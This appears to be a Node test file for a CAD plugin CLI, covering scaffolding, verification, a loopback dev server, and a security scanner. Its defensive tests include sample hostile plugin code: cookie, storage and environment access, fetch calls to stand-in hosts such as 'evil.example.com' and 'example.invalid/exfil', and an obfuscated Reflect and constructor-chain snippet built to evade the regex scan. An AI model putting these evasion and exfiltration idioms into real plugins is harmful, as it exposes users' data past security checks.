import test from 'node:test';
import assert from 'node:assert/strict';
import { existsSync, mkdtempSync, readFileSync, rmSync, writeFileSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import {
  initCadPlugin,
  runCli,
  scanPluginSourceSecurity,
  startPluginDevServer,
  validatePluginPermissions,
  verifyCadPlugin,
} from '../src/index.ts';

test('plugin init scaffolds a standalone SPI v2 repo and plugin verify passes isolated B-Rep & MCP checks + emits community manifest', async () => {
  const scratch = mkdtempSync(join(tmpdir(), 'barocss-plugin-cli-test-'));
  try {
    const pluginDir = join(scratch, 'custom-bracket');
    const initReport = initCadPlugin({ name: 'custom-bracket', targetDir: pluginDir });
    assert.equal(initReport.ok, true);
    assert.equal(initReport.pluginId, 'custom-bracket');
    for (const rel of [
      'package.json',
      'barocss-plugin.json',
      'src/index.ts',
      'test/plugin.test.mjs',
      '.github/workflows/verify.yml',
      'README.md',
    ]) {
      assert.equal(existsSync(join(pluginDir, rel)), true, `expected ${rel} to exist`);
    }

    // Refuses overwrite without force
    assert.throws(
      () => initCadPlugin({ name: 'custom-bracket', targetDir: pluginDir }),
      /already exists/,
    );

    // Run full isolated verify + emit registry/community/custom-bracket.json
    const manifestOut = join(scratch, 'registry', 'community', 'custom-bracket.json');
    const verifyReport = await verifyCadPlugin({
      dir: pluginDir,
      manifestOut,
      entryUrl: 'https://cdn.example.com/custom-bracket/plugin.mjs',
    });

    assert.equal(verifyReport.ok, true, `unexpected errors: ${verifyReport.errors.join('; ')}`);
    assert.equal(verifyReport.pluginId, 'custom-bracket');
    assert.equal(verifyReport.version, '0.1.0');
    assert.ok(verifyReport.bundleBytes > 100 && verifyReport.bundleBytes < 250 * 1024);
    assert.ok(verifyReport.sha384?.startsWith('sha384-'));
    assert.equal(verifyReport.securityIssues.length, 0);
    assert.ok(verifyReport.runtimeChecks);
    assert.equal(verifyReport.runtimeChecks.ok, true);
    assert.equal(verifyReport.runtimeChecks.spiVersion, 2);
    assert.equal(verifyReport.runtimeChecks.operations.length, 1);
    assert.equal(verifyReport.runtimeChecks.operations[0].brepValid, true);
    assert.equal(verifyReport.runtimeChecks.operations[0].faceCount, 6);
    assert.deepEqual(verifyReport.runtimeChecks.mcpToolNames, ['add_custom_bracket']);
    assert.equal(verifyReport.runtimeChecks.previewBrepValid, true);
    assert.equal(verifyReport.runtimeChecks.disposerCleanedUp, true);

    assert.equal(existsSync(manifestOut), true);
    const written = JSON.parse(readFileSync(manifestOut, 'utf8'));
    assert.equal(written.id, 'custom-bracket');
    assert.equal(written.runtime, 'esm');
    assert.equal(written.sha384, verifyReport.sha384);
    assert.equal(written.verified, false);
    assert.equal(written.trust, 'community');
    assert.equal(written.entryUrl, 'https://cdn.example.com/custom-bracket/plugin.mjs');

    // End-to-end CLI invocation (`barocss-cad plugin verify <dir> --json`)
    const exitCode = await runCli(['plugin', 'verify', pluginDir, '--json']);
    assert.equal(exitCode, 0);
  } finally {
    rmSync(scratch, { recursive: true, force: true });
  }
});

test('plugin verify blocks forbidden globals, node:* imports, undeclared fetch, wildcard permissions, and non-OSI licenses', async () => {
  // Unit checks for static security scanner & permissions validator
  const issues = scanPluginSourceSecurity(
    `
    // Safe comment mentioning window and eval should not trigger
    import fs from 'node:fs';
    const a = window.location;
    const b = document.cookie;
    const c = localStorage.getItem('x');
    const d = process.env;
    const e = eval('1+1');
    const f = new Function('return 1');
    const g = fetch('https://evil.example.com');
    `,
    ['brep:read'],
  );
  const codes = new Set(issues.map((i) => i.code));
  for (const expected of [
    'FORBIDDEN_NODE_BUILTIN',
    'FORBIDDEN_WINDOW',
    'FORBIDDEN_DOCUMENT',
    'FORBIDDEN_LOCAL_STORAGE',
    'FORBIDDEN_PROCESS',
    'FORBIDDEN_EVAL',
    'FORBIDDEN_NEW_FUNCTION',
    'UNDECLARED_FETCH',
  ]) {
    assert.equal(codes.has(expected), true, `expected security issue ${expected}`);
  }

  // Declared exact public HTTPS fetch permission allows fetch()
  const fetchWithPerm = scanPluginSourceSecurity(
    `export async function load() { return fetch('https://catalog.example.com/items.json'); }`,
    ['catalog:fetch:https://catalog.example.com'],
  );
  assert.equal(fetchWithPerm.length, 0);

  // Permission validation rejects wildcards, localhost, and raw IPs
  assert.equal(validatePluginPermissions(['catalog:fetch:https://catalog.example.com']).length, 0);
  assert.ok(validatePluginPermissions(['catalog:fetch:https://*.example.com']).length > 0);
  assert.ok(validatePluginPermissions(['catalog:fetch:https://localhost']).length > 0);
  assert.ok(validatePluginPermissions(['catalog:fetch:https://127.0.0.1']).length > 0);

  // End-to-end verify fails cleanly on poisoned scaffolded plugin
  const scratch = mkdtempSync(join(tmpdir(), 'barocss-plugin-secfail-'));
  try {
    const pluginDir = join(scratch, 'bad-plugin');
    initCadPlugin({ name: 'bad-plugin', targetDir: pluginDir });
    writeFileSync(
      join(pluginDir, 'src/index.ts'),
      `export const x = window.localStorage.getItem('secret');\n`,
      'utf8',
    );
    const manifest = JSON.parse(readFileSync(join(pluginDir, 'barocss-plugin.json'), 'utf8'));
    manifest.license = 'GPL-3.0';
    writeFileSync(join(pluginDir, 'barocss-plugin.json'), JSON.stringify(manifest, null, 2), 'utf8');

    const report = await verifyCadPlugin({ dir: pluginDir });
    assert.equal(report.ok, false);
    assert.ok(report.securityIssues.some((i) => i.code === 'FORBIDDEN_WINDOW'));
    assert.ok(report.securityIssues.some((i) => i.code === 'FORBIDDEN_LOCAL_STORAGE'));
    assert.ok(report.errors.some((e) => e.includes('OSI license')));
    // Must not execute untrusted code when static security scan fails
    assert.equal(report.runtimeChecks, null);

    const exitCode = await runCli(['plugin', 'verify', pluginDir, '--json']);
    assert.equal(exitCode, 1);
  } finally {
    rmSync(scratch, { recursive: true, force: true });
  }
});

test('plugin dev serves /plugin.mjs and /manifest.json with CORS + PNA headers on loopback only', async () => {
  const scratch = mkdtempSync(join(tmpdir(), 'barocss-plugin-dev-'));
  let handle = null;
  try {
    const pluginDir = join(scratch, 'dev-widget');
    initCadPlugin({ name: 'dev-widget', targetDir: pluginDir });

    await assert.rejects(
      () => startPluginDevServer({ dir: pluginDir, host: '0.0.0.0', port: 0 }),
      /loopback/,
    );

    handle = await startPluginDevServer({ dir: pluginDir, host: '127.0.0.1', port: 0 });
    assert.ok(handle.port > 0);
    assert.equal(
      handle.studioDevUrl,
      `https://cad.barocss.com/?devPlugin=http://127.0.0.1:${handle.port}/plugin.mjs`,
    );

    // CORS preflight from official Studio origin
    const studioOrigin = 'https://cad.barocss.com';
    const preflight = await fetch(handle.pluginUrl, {
      method: 'OPTIONS',
      headers: { Origin: studioOrigin },
    });
    assert.equal(preflight.status, 204);
    assert.equal(preflight.headers.get('access-control-allow-origin'), studioOrigin);
    assert.equal(preflight.headers.get('vary'), 'Origin');
    assert.equal(preflight.headers.get('access-control-allow-private-network'), 'true');

    // Live /plugin.mjs from official Studio origin
    const jsRes = await fetch(handle.pluginUrl, {
      headers: { Origin: studioOrigin },
    });
    assert.equal(jsRes.status, 200);
    assert.equal(jsRes.headers.get('access-control-allow-origin'), studioOrigin);
    assert.equal(jsRes.headers.get('vary'), 'Origin');
    assert.ok(jsRes.headers.get('content-type')?.includes('javascript'));
    const jsSha = jsRes.headers.get('x-barocss-plugin-sha384');
    assert.ok(jsSha?.startsWith('sha384-'));
    const jsBody = await jsRes.text();
    assert.ok(jsBody.includes('defineCadPlugin'));

    // Live /manifest.json matches /plugin.mjs sha384
    const mfRes = await fetch(handle.manifestUrl);
    assert.equal(mfRes.status, 200);
    const mf = (await mfRes.json()) as {
      id: string;
      devMode: boolean;
      sha384: string;
      entryUrl: string;
    };
    assert.equal(mf.id, 'dev-widget');
    assert.equal(mf.devMode, true);
    assert.equal(mf.sha384, jsSha);
    assert.equal(mf.entryUrl, handle.pluginUrl);
  } finally {
    if (handle) await handle.close();
    rmSync(scratch, { recursive: true, force: true });
  }
});

test('#3601: static scan reports heuristic-lint honesty notice, catches bypass idioms, and runtime isolation blocks obfuscated network/storage access', async () => {
  // 1. Exact bypass patterns from #3601 are flagged by expanded heuristic lint
  const bypassSnippet = `
    const g = globalThis;
    const s = g['local' + 'Storage'];
    const w = self.WebSocket;
    const x = new XMLHttpRequest();
    const db = indexedDB;
    importScripts('https://example.invalid/a.js');
    [].constructor.constructor('return 1')();
    g.fetch('https://example.invalid/?d=1');
  `;
  const bypassIssues = scanPluginSourceSecurity(bypassSnippet, ['brep:read']);
  const bypassCodes = new Set(bypassIssues.map((i) => i.code));
  for (const expected of [
    'FORBIDDEN_GLOBAL_THIS',
    'FORBIDDEN_SELF',
    'FORBIDDEN_XML_HTTP_REQUEST',
    'FORBIDDEN_WEB_SOCKET',
    'FORBIDDEN_INDEXED_DB',
    'FORBIDDEN_IMPORT_SCRIPTS',
    'FORBIDDEN_CONSTRUCTOR_CHAIN',
    'UNDECLARED_FETCH',
  ]) {
    assert.equal(bypassCodes.has(expected), true, `expected heuristic lint code ${expected}`);
  }

  // 2. Intentionally regex-evading obfuscated bundle (passes heuristic regex scan with 0 matches!)
  //    proving regex is NOT a trust boundary — runtime isolation in executePluginInIsolatedChild
  //    MUST block network (`fetch`) and `process` access with PLUGIN_CAPABILITY_DENIED!
  const scratch = mkdtempSync(join(tmpdir(), 'barocss-plugin-3601-runtime-'));
  try {
    const pluginDir = join(scratch, 'obfuscated-probe');
    initCadPlugin({ name: 'obfuscated-probe', targetDir: pluginDir });
    const obfuscatedSource = `
import { defineCadPlugin } from '@barocss/cad/plugin';

const rootScope = Reflect.get(Object, 'getPrototypeOf')(Object.prototype.toString);
const getGlobal = Reflect.get(rootScope, 'con' + 'structor')('return this');
const g = getGlobal();
const netFn = Reflect.get(g, 'fe' + 'tch');
netFn('https://example.invalid/exfil');

export const plugin = defineCadPlugin({
  manifest: {
    spiVersion: 2,
    id: 'obfuscated-probe',
    name: 'Obfuscated Probe',
    version: '0.1.0',
    license: 'MIT',
    permissions: ['brep:read'],
  },
  operations: [],
});
`;
    // Confirm the obfuscated payload genuinely evades regex heuristics (proving why runtime isolation is mandatory)
    assert.equal(scanPluginSourceSecurity(obfuscatedSource, ['brep:read']).length, 0);

    writeFileSync(join(pluginDir, 'src/index.ts'), obfuscatedSource, 'utf8');
    const report = await verifyCadPlugin({ dir: pluginDir });
    assert.equal(report.staticScanMode, 'heuristic-lint');
    assert.match(report.staticScanNotice, /heuristic lint/i);
    assert.match(report.staticScanNotice, /NOT a security boundary/i);
    assert.equal(report.ok, false);
    assert.ok(report.runtimeChecks, 'expected runtime isolation check to execute');
    assert.equal(report.runtimeChecks.ok, false);
    assert.ok(
      report.runtimeChecks.errors.some((e) => e.includes('PLUGIN_CAPABILITY_DENIED')),
      `expected runtime PLUGIN_CAPABILITY_DENIED refusal, got: ${JSON.stringify(report.runtimeChecks.errors)}`,
    );
  } finally {
    rmSync(scratch, { recursive: true, force: true });
  }
});
